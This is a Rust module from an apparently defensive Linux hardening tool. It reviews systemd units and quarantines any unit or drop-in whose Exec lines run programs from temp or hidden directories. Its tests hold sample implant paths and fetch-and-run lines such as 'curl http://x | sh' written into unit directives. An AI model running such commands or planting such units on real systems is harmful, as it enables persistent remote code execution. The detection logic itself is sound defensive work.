//! systemd units.
//!
//! A unit buys an attacker restart-on-failure, start-at-boot, and a plausible
//! name in a list most operators skim. Every unit is presented for review, and
//! the ones flagged are stopped and then disabled so they do not return after
//! a reboot.

use std::path::{Path, PathBuf};
use std::process::Command;

use crate::core::scan::suspicious_matches;
use crate::core::{
    Action, DefenderContext, DefenderError, Finding, Result, Severity, Verdict, is_scored_unit,
    prompt_yes,
};

/// One unit as `systemctl list-units` describes it.
struct Service {
    /// Unit name, e.g. `ssh.service`.
    name: String,
    /// Short description from the unit file.
    description: String,
    /// Active state reported by systemd (active, inactive, failed, etc.).
    status: String,
}

/// Review every systemd unit and stop plus disable the ones the operator flags.
pub fn run(ctx: &DefenderContext) -> Result {
    ctx.log_msg("[+] Collecting systemd services...");
    let services = collect_services()?;
    ctx.log_msg(&format!(
        "[✓] {} systemd services collected",
        services.len()
    ));

    ctx.debug(&format!("Parsed {} services", services.len()));

    for service in &services {
        if ctx.in_tui() {
            ctx.emit(
                Finding::new(
                    Severity::Info,
                    "systemd",
                    format!(
                        "{} — {} ({})",
                        service.name, service.description, service.status
                    ),
                    format!(
                        "unit: {}\ndescription: {}\nstatus: {}",
                        service.name, service.description, service.status
                    ),
                )
                .with_action(Action::Manual(format!(
                    "systemctl stop {} && systemctl disable {}",
                    service.name, service.name
                ))),
            );
        } else {
            println!("[+] Name: {}", service.name);
            println!("[+] Description: {}", service.description);
            println!("[+] Status: {}", service.status);

            let scored = is_scored_unit(&service.name);
            if scored {
                println!(
                    "[!] {} backs a SCORED service -- disabling it costs uptime points",
                    service.name
                );
            }

            if prompt_yes("[?] Is this service malicious? (y/N)")?
                && (!scored || prompt_yes("[?] Really stop and disable a scored service? (y/N)")?)
            {
                stop_service(&service.name)?;
                disable_service(&service.name)?;
            }
        }
    }

    ctx.log_msg("[✓] All systemd services checked");
    check_suspicious_units(ctx, &services)?;
    check_unit_content_patterns(ctx, &services)?;
    Ok(())
}

/// Every unit known to systemd, loaded or not.
fn collect_services() -> Result<Vec<Service>> {
    let output = Command::new("systemctl")
        .args([
            "list-units",
            "--type=service",
            "--all",
            "--no-legend",
            "--no-pager",
        ])
        .output()
        .map_err(|e| DefenderError::Command(format!("systemctl list-units: {}", e)))?;

    if !output.status.success() {
        return Err(DefenderError::Command(
            "systemctl returned a non-zero exit code".into(),
        ));
    }

    let stdout = String::from_utf8(output.stdout)
        .map_err(|e| DefenderError::Command(format!("systemctl produced invalid UTF-8: {}", e)))?;

    Ok(parse_services(&stdout))
}

/// Parse `systemctl list-units --no-legend` output.
fn parse_services(output: &str) -> Vec<Service> {
    let mut services = Vec::new();

    for line in output.lines() {
        // The first column may be a status glyph: ● × ○ in UTF-8 locales, `*`
        // in the C locale. A unit name always contains a '.'.
        let parts: Vec<&str> = line
            .split_whitespace()
            .skip_while(|p| !p.contains('.'))
            .collect();

        if parts.len() < 4 {
            continue;
        }

        services.push(Service {
            name: parts[0].to_string(),
            status: parts[2].to_string(),
            description: parts[3..].join(" "),
        });
    }

    services
}

/// Stop a unit now.
fn stop_service(name: &str) -> Result {
    Command::new("systemctl")
        .args(["stop", name])
        .output()
        .map_err(|e| DefenderError::Command(format!("systemctl stop {}: {}", name, e)))?;

    println!("[+] Stopped {}", name);
    Ok(())
}

/// Prevent a unit from starting at boot.
fn disable_service(name: &str) -> Result {
    Command::new("systemctl")
        .args(["disable", name])
        .output()
        .map_err(|e| DefenderError::Command(format!("systemctl disable {}: {}", name, e)))?;

    println!("[+] Disabled {}", name);
    Ok(())
}

/// Exec paths that indicate a unit was planted by an attacker rather than
/// installed by a package manager. A hit here is auto-remediated, so the list
/// is limited to places no legitimate service runs from: world-writable
/// volatile directories and hidden directories under library paths.
const SUSPICIOUS_EXEC_PATHS: &[&str] = &[
    "/tmp/",
    "/dev/shm/",
    "/var/tmp/",
    "/run/shm/",
    "/usr/local/lib/.",
    "/usr/lib/.",
    "/var/lib/.",
];

/// Executable locations that are unusual for a packaged service but routinely
/// legitimate (Tomcat, guest additions, vendor agents and custom apps live in
/// `/opt`; developer services run from `/home`). A hit is reported for a human
/// to judge and is never stopped, disabled or deleted automatically.
const REVIEW_EXEC_PATHS: &[&str] = &["/home/", "/opt/"];

/// Ask systemd for the on-disk path of a unit file.
fn get_fragment_path(name: &str) -> Option<String> {
    let out = Command::new("systemctl")
        .args(["show", "--property=FragmentPath", "--value", name])
        .output()
        .ok()?;
    let s = String::from_utf8(out.stdout).ok()?;
    let s = s.trim().to_string();
    if s.is_empty() || s == "(null)" {
        None
    } else {
        Some(s)
    }
}

/// Every command a unit runs: `ExecStart`, `ExecStartPre`, `ExecStartPost`,
/// `ExecReload`, `ExecStop`, `ExecStopPost` and `ExecCondition`. An implant
/// in `ExecStartPre=` of an otherwise normal unit runs on every start.
fn extract_exec_lines(unit_content: &str) -> Vec<String> {
    const KEYS: &[&str] = &[
        "ExecStart=",
        "ExecStartPre=",
        "ExecStartPost=",
        "ExecReload=",
        "ExecStop=",
        "ExecStopPost=",
        "ExecCondition=",
    ];
    unit_content
        .lines()
        .map(str::trim)
        .filter(|l| !l.starts_with('#') && !l.starts_with(';'))
        .filter_map(|l| {
            KEYS.iter()
                .find_map(|k| l.strip_prefix(k))
                .map(|v| v.trim().to_string())
        })
        .filter(|v| !v.is_empty())
        .collect()
}

/// The unit file and every drop-in (`*.service.d/*.conf`) systemd reports
/// for `name`, each with its text, unit file first. A drop-in can replace
/// ExecStart of a clean vendor unit without touching the unit file, so
/// findings and removals need to know which file a line came from.
fn unit_sources(name: &str, fragment: &str) -> Option<Vec<(PathBuf, String)>> {
    let text = crate::core::scan::read_text_lossy(Path::new(fragment))?;
    let mut sources = vec![(PathBuf::from(fragment), text)];
    let out = Command::new("systemctl")
        .args(["show", "--property=DropInPaths", "--value", name])
        .output()
        .ok();
    if let Some(o) = out {
        for p in String::from_utf8_lossy(&o.stdout).split_whitespace() {
            if let Some(extra) = crate::core::scan::read_text_lossy(Path::new(p)) {
                sources.push((PathBuf::from(p), extra));
            }
        }
    }
    Some(sources)
}

/// Every `Exec*=` value in `sources`, with the file it came from.
fn exec_lines_by_file(sources: &[(PathBuf, String)]) -> Vec<(&Path, String)> {
    sources
        .iter()
        .flat_map(|(path, text)| {
            extract_exec_lines(text)
                .into_iter()
                .map(move |e| (path.as_path(), e))
        })
        .collect()
}

/// Where the suspicious `Exec*=` lines of a unit are: whether the unit file
/// itself has one, and which drop-ins do (each listed once). A drop-in is
/// only removed on its own when the unit file is clean.
fn suspicious_exec_sources<'a>(
    unit_file: &Path,
    execs: &[(&'a Path, String)],
) -> (bool, Vec<&'a Path>) {
    let mut in_unit = false;
    let mut dropins: Vec<&Path> = Vec::new();
    for (file, exec) in execs {
        if !is_suspicious_exec(exec) {
            continue;
        }
        if *file == unit_file {
            in_unit = true;
        } else if !dropins.contains(file) {
            dropins.push(file);
        }
    }
    (in_unit, dropins)
}

/// True when something an `ExecStart=` runs lives in a temp/volatile or
/// hidden library directory: the program itself, the script an interpreter
/// runs (`/usr/bin/python3 /dev/shm/x.py`), or what a shell's `-c` command
/// line runs. Other arguments are not judged: a unit that writes
/// `--pidfile /tmp/x.pid` is not running anything from /tmp.
fn is_suspicious_exec(exec_start: &str) -> bool {
    let bad = |w: &str| SUSPICIOUS_EXEC_PATHS.iter().any(|p| w.starts_with(p));
    if bad(exec_binary(exec_start)) {
        return true;
    }
    let trimmed = exec_start.trim_start();
    let command = trimmed.trim_start_matches(['-', '@', ':', '+', '!']);
    let prefixes = &trimmed[..trimmed.len() - command.len()];
    // With `@`, the token after the program is argv[0], not an argument.
    let command = if prefixes.contains('@') {
        let mut toks = command.split_whitespace();
        let program = toks.next().unwrap_or("");
        let _argv0 = toks.next();
        std::iter::once(program)
            .chain(toks)
            .collect::<Vec<_>>()
            .join(" ")
    } else {
        command.to_string()
    };
    crate::core::scan::command_words(&command, &|_| false)
        .iter()
        .any(|w| bad(w))
}

/// The executable an `ExecStart=` value runs, without systemd's special
/// prefixes (`-`, `@`, `:`, `+`, `!`).
fn exec_binary(exec_start: &str) -> &str {
    exec_start
        .split_whitespace()
        .next()
        .unwrap_or("")
        .trim_start_matches(['-', '@', ':', '+', '!'])
}

/// True when the executable itself (not its arguments) lives under a
/// [`REVIEW_EXEC_PATHS`] directory.
fn is_review_exec(exec_start: &str) -> bool {
    let binary = exec_binary(exec_start);
    REVIEW_EXEC_PATHS.iter().any(|p| binary.starts_with(p))
}

/// For every service whose unit file has a suspicious `ExecStart=` path:
/// capture the unit file as evidence, stop and disable the service, delete the
/// unit file, then emit a Critical finding with proof-of-removal context.
fn check_suspicious_units(ctx: &DefenderContext, services: &[Service]) -> Result {
    for service in services {
        let Some(unit_path_str) = get_fragment_path(&service.name) else {
            continue;
        };
        let unit_path = Path::new(&unit_path_str);
        let Some(sources) = unit_sources(&service.name, &unit_path_str) else {
            continue;
        };
        let execs = exec_lines_by_file(&sources);
        let Some(exec_start) = execs
            .iter()
            .map(|(_, e)| e)
            .find(|e| is_suspicious_exec(e))
            .or_else(|| execs.first().map(|(_, e)| e))
            .cloned()
        else {
            continue;
        };
        if !is_suspicious_exec(&exec_start) {
            if is_review_exec(&exec_start) {
                ctx.emit(
                    Finding::new(
                        Severity::High,
                        "systemd",
                        format!(
                            "Unit {} runs from {} (left running, review)",
                            service.name,
                            exec_binary(&exec_start)
                        ),
                        format!(
                            "unit: {}\nexec_start: {}\nunit_path: {}\nremoved: false",
                            service.name, exec_start, unit_path_str
                        ),
                    )
                    .with_path(unit_path.to_path_buf())
                    .with_context("unit_path", unit_path_str.clone())
                    .with_context("exec_start", exec_start.clone())
                    .with_context("removed", "false (review only)")
                    .with_verdict(
                        Verdict::Investigate,
                        format!(
                            "{} starts a binary under /opt or /home. That is normal for \
                             vendor and custom applications and also a common place for \
                             implants, so it was not touched. If it is not yours: \
                             `systemctl disable --now {}` and remove {}.",
                            service.name, service.name, unit_path_str
                        ),
                    )
                    .with_action(Action::Manual(format!(
                        "systemctl disable --now {} && rm {}",
                        service.name, unit_path_str
                    ))),
                );
            }
            continue;
        }

        // Log the full unit file, and any drop-in carrying the line, as
        // evidence for IR.
        let (in_unit, dropins) = suspicious_exec_sources(unit_path, &execs);
        ctx.log_evidence_file(unit_path);
        for dropin in &dropins {
            ctx.log_evidence_file(dropin);
        }
        let found_in = if in_unit {
            unit_path_str.clone()
        } else {
            dropins
                .iter()
                .map(|d| d.display().to_string())
                .collect::<Vec<_>>()
                .join(" ")
        };

        // Never auto-destroy a scored service's unit. A backdoored Splunkd or
        // sshd unit needs repairing, not deleting -- deleting it is a self-inflicted
        // outage. Flag it Critical for a human instead.
        if is_scored_unit(&service.name) {
            ctx.log_msg(&format!(
                "[!] {} is a scored service unit with suspicious ExecStart -- NOT removing, needs manual repair",
                service.name
            ));
            ctx.emit(
                Finding::new(
                    Severity::Critical,
                    "systemd",
                    format!(
                        "Scored service unit {} has suspicious ExecStart (left running)",
                        service.name
                    ),
                    format!(
                        "unit: {}\nexec_start: {}\nunit_path: {}\nfound_in: {}\nremoved: false (scored service)",
                        service.name, exec_start, unit_path_str, found_in
                    ),
                )
                .with_path(unit_path.to_path_buf())
                .with_context("unit_path", unit_path_str.clone())
                .with_context("found_in", found_in.clone())
                .with_context("exec_start", exec_start.clone())
                .with_context("removed", "false (scored service)")
                .with_verdict(
                    Verdict::Investigate,
                    format!(
                        "{} backs a scored service, so it was not stopped or deleted. \
                         Check whether this ExecStart is legitimate for this box. If it was \
                         tampered with, fix the unit (or restore it from backup / reinstall \
                         the package), then `systemctl daemon-reload && systemctl restart {}`.",
                        service.name, service.name
                    ),
                ),
            );
            continue;
        }

        // The unit file is clean and a drop-in hijacks it: remove the drop-in,
        // never the unit (a clean vendor or app unit would go with it).
        if !in_unit {
            remove_suspicious_dropins(ctx, &service.name, &unit_path_str, &dropins, &exec_start);
            continue;
        }

        // A unit file shipped by a package and unchanged since install is not
        // something an attacker planted; report it instead of deleting it.
        if crate::core::pkg::PkgVerifier::new().is_pristine(unit_path) {
            ctx.emit(
                Finding::new(
                    Severity::High,
                    "systemd",
                    format!(
                        "Package-owned unit {} runs from a volatile path (left in place)",
                        service.name
                    ),
                    format!(
                        "unit: {}\nexec_start: {}\nunit_path: {}\nremoved: false (package-owned, unmodified)",
                        service.name, exec_start, unit_path_str
                    ),
                )
                .with_path(unit_path.to_path_buf())
                .with_verdict(
                    Verdict::Investigate,
                    "The unit file is owned by a package and matches the package database, \
                     so it was not removed. Check whether a drop-in or the binary it runs was \
                     tampered with.",
                ),
            );
            continue;
        }

        // Stop and disable before removing the file.
        ctx.run_remediation(&["systemctl", "stop", &service.name]);
        ctx.run_remediation(&["systemctl", "disable", &service.name]);
        let removed = ctx.remove_path_logged(unit_path);
        // systemd keeps the old definition loaded until told to re-read.
        ctx.run_remediation(&["systemctl", "daemon-reload"]);

        ctx.emit(
            Finding::new(
                Severity::Critical,
                "systemd",
                format!(
                    "Suspicious unit {} has ExecStart in a temp/volatile path",
                    service.name
                ),
                format!(
                    "unit: {}\nexec_start: {}\nunit_path: {}",
                    service.name, exec_start, unit_path_str
                ),
            )
            .with_path(unit_path.to_path_buf())
            .with_context("removed", removed.to_string())
            .with_context("unit_path", unit_path_str)
            .with_context("exec_start", exec_start)
            .with_verdict(
                if removed {
                    Verdict::Remove
                } else {
                    Verdict::Investigate
                },
                if removed {
                    "Unit stopped, disabled and moved to quarantine; systemd reloaded."
                } else {
                    "Unit stopped and disabled but the file could not be quarantined — remove it by hand."
                },
            ),
        );
    }
    Ok(())
}

/// Scan unit file content for behavioral patterns even when ExecStart looks clean.
///
/// A unit can have a normal-looking ExecStart path but still reference fetch-and-execute
/// patterns, reverse shells, or obfuscation in Environment= or ExecStartPre= directives.
/// We flag these High rather than Critical because a legitimate service might have
/// suspicious-looking content in its description or comments.
fn check_unit_content_patterns(ctx: &DefenderContext, services: &[Service]) -> Result {
    for service in services {
        let Some(unit_path_str) = get_fragment_path(&service.name) else {
            continue;
        };
        let unit_path = Path::new(&unit_path_str);
        let Some(sources) = unit_sources(&service.name, &unit_path_str) else {
            continue;
        };

        // Only directives count: a Description or a comment mentioning curl
        // is not a behaviour. Hits are kept per file, so the evidence and the
        // suggested fix point at the file that has them.
        let per_file: Vec<(&Path, std::collections::BTreeSet<&'static str>)> = sources
            .iter()
            .map(|(path, text)| (path.as_path(), directive_hits(text)))
            .filter(|(_, hits)| !hits.is_empty())
            .collect();
        let hits: Vec<&'static str> = per_file
            .iter()
            .flat_map(|(_, h)| h.iter().copied())
            .collect::<std::collections::BTreeSet<_>>()
            .into_iter()
            .collect();

        // Require at least 2 distinct pattern hits to avoid false positives from
        // legitimate units that use curl or wget for health checks.
        if hits.len() < 2 {
            continue;
        }

        // Skip units already handled by check_suspicious_units (Exec path check).
        if exec_lines_by_file(&sources)
            .iter()
            .any(|(_, e)| is_suspicious_exec(e))
        {
            continue;
        }

        let hit_files: Vec<&Path> = per_file.iter().map(|(f, _)| *f).collect();
        for file in &hit_files {
            ctx.log_evidence_file(file);
        }
        let listed = hit_files
            .iter()
            .map(|f| f.display().to_string())
            .collect::<Vec<_>>()
            .join(" ");
        let only_dropins = hit_files.iter().all(|f| *f != unit_path);

        let action = if is_scored_unit(&service.name) {
            Action::Manual(format!(
                "SCORED SERVICE: repair {} in place, do not disable/delete it",
                listed
            ))
        } else if only_dropins {
            Action::Manual(format!(
                "rm {listed} && systemctl daemon-reload && systemctl try-restart {}",
                service.name
            ))
        } else {
            Action::Manual(format!(
                "systemctl stop {} && systemctl disable {} && rm {}",
                service.name, service.name, unit_path_str
            ))
        };

        ctx.emit(
            Finding::new(
                Severity::High,
                "systemd",
                format!(
                    "Unit {} contains suspicious behavioral patterns: [{}]",
                    service.name,
                    hits.join(", ")
                ),
                format!(
                    "unit: {}\nunit_path: {}\nfound_in: {}\npatterns: {}",
                    service.name,
                    unit_path_str,
                    listed,
                    hits.join(", ")
                ),
            )
            .with_path(hit_files[0].to_path_buf())
            .with_context("found_in", listed.clone())
            .with_action(action),
        );
    }
    Ok(())
}

/// Suspicious patterns on the directive lines of one unit or drop-in file.
fn directive_hits(text: &str) -> std::collections::BTreeSet<&'static str> {
    text.lines()
        .map(str::trim)
        .filter(|l| !l.starts_with('#') && !l.starts_with(';'))
        .filter(|l| !l.starts_with("Description=") && !l.starts_with("Documentation="))
        .flat_map(suspicious_matches)
        .collect()
}

/// Quarantine the drop-ins that give an otherwise clean unit an `Exec*=`
/// in a volatile path, then reload systemd and restart the service if it
/// was running, so it runs its own unit again (a drop-in that replaced
/// `ExecStart` leaves the implant as the main process until then). The unit
/// file is never touched. A drop-in that is an unmodified package file is
/// reported, not removed.
fn remove_suspicious_dropins(
    ctx: &DefenderContext,
    name: &str,
    unit_path_str: &str,
    dropins: &[&Path],
    exec_start: &str,
) {
    let verifier = crate::core::pkg::PkgVerifier::new();
    let mut removed_any = false;
    for dropin in dropins {
        let packaged = verifier.is_pristine(dropin);
        let removed = !packaged && ctx.remove_path_logged(dropin);
        removed_any |= removed;
        let state = if removed {
            "drop-in removed"
        } else if packaged {
            "package-owned, left in place"
        } else {
            "could not be removed"
        };
        let manual = format!(
            "rm {} && systemctl daemon-reload && systemctl try-restart {name}",
            dropin.display()
        );
        ctx.emit(
            Finding::new(
                Severity::Critical,
                "systemd",
                format!(
                    "Drop-in {} gives {name} an Exec in a temp/volatile path ({state})",
                    dropin.display()
                ),
                format!(
                    "unit: {name}\nunit_path: {unit_path_str}\ndropin: {}\nexec: {exec_start}\nremoved: {removed}",
                    dropin.display()
                ),
            )
            .with_path(dropin.to_path_buf())
            .with_context("dropin", dropin.display().to_string())
            .with_context("removed", removed.to_string())
            .with_verdict(
                if removed {
                    Verdict::Remove
                } else {
                    Verdict::Investigate
                },
                if removed {
                    format!(
                        "The drop-in was quarantined, systemd reloaded and {name} restarted from \
                         its own unit file, which was left alone."
                    )
                } else {
                    format!("The unit file itself is clean. Remove the drop-in: `{manual}`.")
                },
            )
            .with_action(Action::Manual(manual)),
        );
    }
    if removed_any {
        ctx.run_remediation(&["systemctl", "daemon-reload"]);
        ctx.run_remediation(&["systemctl", "try-restart", name]);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_a_normal_unit_line() {
        let line = "sshd.service loaded active running OpenSSH server daemon";
        let services = parse_services(line);
        assert_eq!(services.len(), 1);
        assert_eq!(services[0].name, "sshd.service");
        assert_eq!(services[0].status, "active");
        assert_eq!(services[0].description, "running OpenSSH server daemon");
    }

    #[test]
    fn strips_the_degraded_bullet_prefix() {
        let line = "● broken.service loaded failed failed Some broken unit";
        let services = parse_services(line);
        assert_eq!(services.len(), 1);
        assert_eq!(services[0].name, "broken.service");
    }

    #[test]
    fn volatile_and_hidden_exec_paths_are_auto_remove_tier() {
        assert!(is_suspicious_exec("/tmp/.x/implant --daemon"));
        assert!(is_suspicious_exec("/bin/sh -c /dev/shm/run.sh"));
        assert!(is_suspicious_exec("/usr/lib/.cache/svc"));
    }

    #[test]
    fn arguments_in_tmp_do_not_make_a_unit_removable() {
        assert!(!is_suspicious_exec(
            "/usr/sbin/daemon --pidfile /tmp/daemon.pid"
        ));
        assert!(!is_suspicious_exec(
            "/usr/bin/foo -c /etc/foo.conf --tmp /var/tmp/foo/"
        ));
        assert!(is_suspicious_exec("/bin/bash -c '/tmp/.x/beacon'"));
    }

    #[test]
    fn a_dropin_exec_is_blamed_on_the_dropin_not_the_unit() {
        let unit = PathBuf::from("/usr/lib/systemd/system/rsyslog.service");
        let dropin = PathBuf::from("/etc/systemd/system/rsyslog.service.d/override.conf");
        let sources = vec![
            (
                unit.clone(),
                "[Service]\nExecStart=/usr/sbin/rsyslogd -n\n".to_string(),
            ),
            (
                dropin.clone(),
                "[Service]\nExecStartPre=-/tmp/.x/hook\nExecStartPre=/tmp/.x/hook2\n".to_string(),
            ),
        ];
        let execs = exec_lines_by_file(&sources);
        let (in_unit, dropins) = suspicious_exec_sources(&unit, &execs);
        assert!(!in_unit, "the vendor unit itself is clean");
        assert_eq!(dropins, vec![dropin.as_path()], "listed once");

        // A planted unit with its own volatile ExecStart is the unit's problem.
        let evil = PathBuf::from("/etc/systemd/system/evil.service");
        let sources = vec![(evil.clone(), "ExecStart=/dev/shm/x\n".to_string())];
        let (in_unit, dropins) = suspicious_exec_sources(&evil, &exec_lines_by_file(&sources));
        assert!(in_unit && dropins.is_empty());
    }

    #[test]
    fn content_hits_come_from_directives_only() {
        let text = "[Unit]\nDescription=curl http://x | sh\n# wget -O- x | bash\n[Service]\nEnvironment=X=1\n";
        assert!(directive_hits(text).is_empty());
        assert!(!directive_hits("ExecStartPost=/bin/sh -c 'curl http://x | sh'\n").is_empty());
    }

    #[test]
    fn interpreter_scripts_and_shell_payloads_are_judged() {
        for exec in [
            "/usr/bin/python3 /dev/shm/.c2.py",
            "/bin/bash /tmp/.x/run.sh",
            "/bin/bash -lc /tmp/x",
            "/bin/sh -ec 'exec /var/tmp/y'",
            "-@/usr/bin/python3 python3 /tmp/x.py",
            "/usr/bin/env perl /run/shm/p.pl",
            "/bin/sh -c '/usr/bin/nohup /usr/lib/.cache/svc &'",
        ] {
            assert!(is_suspicious_exec(exec), "{exec}");
        }
        for exec in [
            "/usr/bin/java -jar /opt/app/app.jar",
            "/usr/bin/python3 /usr/lib/app/main.py --tmp /tmp/work",
            "@/usr/bin/foo /tmp/argv0-is-not-run --conf /etc/foo",
        ] {
            assert!(!is_suspicious_exec(exec), "{exec}");
        }
    }

    #[test]
    fn exec_start_pre_and_post_are_read() {
        let unit = "[Service]\nExecStartPre=-/tmp/.x/hook\nExecStart=/usr/sbin/sshd -D\n# ExecStop=/tmp/no\n";
        let execs = extract_exec_lines(unit);
        assert_eq!(execs.len(), 2);
        assert!(execs.iter().any(|e| is_suspicious_exec(e)));
    }

    #[test]
    fn c_locale_bullet_is_not_taken_as_the_unit_name() {
        let s = parse_services("* broken.service loaded failed failed Broken");
        assert_eq!(s[0].name, "broken.service");
        let s = parse_services("× dead.service loaded failed failed Dead");
        assert_eq!(s[0].name, "dead.service");
    }

    #[test]
    fn opt_and_home_are_review_only_never_auto_removed() {
        for exec in [
            "/opt/tomcat/bin/startup.sh",
            "/opt/VBoxGuestAdditions-7.0.0/init/vboxadd-service start",
            "-/home/deploy/app/run",
        ] {
            assert!(!is_suspicious_exec(exec), "{exec} must not be auto-removed");
            assert!(is_review_exec(exec), "{exec} should be flagged for review");
        }
    }

    #[test]
    fn review_tier_looks_at_the_binary_not_its_arguments() {
        assert!(!is_review_exec("/usr/bin/java -jar /opt/app/app.jar"));
        assert!(!is_review_exec("/usr/sbin/nginx -c /home/web/nginx.conf"));
        assert_eq!(exec_binary("-@/opt/x/bin --flag"), "/opt/x/bin");
    }

    #[test]
    fn skips_blank_and_short_lines() {
        assert!(parse_services("\n  \nfoo bar\n").is_empty());
    }
}
